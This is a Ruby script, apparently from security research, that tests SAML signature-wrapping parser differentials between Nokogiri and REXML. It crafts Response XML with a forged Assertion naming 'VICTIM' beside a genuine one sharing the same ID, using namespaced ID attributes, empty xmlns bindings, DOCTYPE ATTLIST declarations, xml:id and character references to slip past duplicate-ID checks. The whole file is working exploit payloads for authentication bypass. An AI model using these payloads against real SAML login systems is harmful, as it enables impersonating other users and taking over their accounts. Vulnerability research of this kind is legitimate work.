gem 'rexml','3.2.6'; gem 'nokogiri','1.16.5'
require 'rexml/document'; require 'rexml/xpath'; require 'nokogiri'
P="urn:oasis:names:tc:SAML:2.0:protocol"; A="urn:oasis:names:tc:SAML:2.0:assertion"
X="ID_GEN"; NS={'p'=>P,'a'=>A}
REXML::Document::entity_expansion_limit = 0 rescue nil

def check(label, xml)
  puts "===== #{label} ====="
  begin
    nd = Nokogiri::XML(xml){|c| c.strict.nonet}
    rn = nd.xpath("//*[@ID=$id]", nil, {'id'=>"ID_GEN"})
    puts "  NOKO count=#{rn.length}#{rn.length>1 ? ' GUARD-REJECT':''}"
  rescue => e; puts "  NOKO ERR #{e.class}: #{e.message[0,70]}"; end
  begin
    rd = REXML::Document.new(xml).root
    node = REXML::XPath.first(rd, "/p:Response/a:Assertion[@ID=$id]/a:Subject/a:NameID", {'p'=>P,'a'=>A}, {'id'=>"ID_GEN"})
    puts "  REXML served=#{node && node.text}"
  rescue => e; puts "  REXML ERR #{e.class}: #{e.message[0,70]}"; end
end

hdr='<p:Response xmlns:p="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:a="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:xx="http://x/">'
gen='<a:Assertion ID="ID_GEN"><a:Subject><a:NameID>ATTACKER</a:NameID></a:Subject></a:Assertion>'
def frg(idattr, extra=''); %Q{<a:Assertion #{extra} #{idattr}><a:Subject><a:NameID>VICTIM</a:NameID></a:Subject></a:Assertion>}; end

# 1: prefix bound to empty uri
check("forged p:ID (protocol prefix)", hdr+frg('p:ID="ID_GEN"')+gen+'</p:Response>')
# 2: prefix bound to empty string xmlns:e=""
check("forged e:ID, xmlns:e=''", hdr+frg('e:ID="ID_GEN"','xmlns:e=""')+gen+'</p:Response>')
# 3: forged redeclares a prefix locally with empty
check("forged ID with local xmlns='' default", hdr+frg('ID="ID_GEN"','xmlns=""')+gen+'</p:Response>')
# 4: DOCTYPE ATTLIST default ID on genuine-type only (libxml adds, rexml not) - put forged plain, hope noko dedups? 
dt='<!DOCTYPE p:Response [ <!ATTLIST a:Assertion ID ID #IMPLIED> ]>'
check("DOCTYPE ATTLIST ID-type, forged plain ID", '<?xml version="1.0"?>'+dt+hdr+frg('ID="ID_GEN"')+gen+'</p:Response>')
# 5: forged uses xml:id instead of ID
check("forged xml:id", hdr+frg('xml:id="ID_GEN"')+gen+'</p:Response>')
# 6: genuine first then forged - order swap with plain (both count2 expected)
check("order: genuine then forged plain", hdr+gen+frg('ID="ID_GEN"')+'</p:Response>')
# 7: forged nested INSIDE genuine's signature-excluded area? place forged as child of Response but genuine wraps? 
# 8: namespace redefinition: rebind 'a' after forged so noko sees forged element in different ns (ID attr still plain->noko counts). skip
# 9: forged ID value with entity (expansion disabled in rexml -> rexml value '&#x49;D_GEN'? numeric char ref always expands)
check("forged ID numeric charref first letter", hdr+frg('ID="&#x49;D_GEN"')+gen+'</p:Response>')
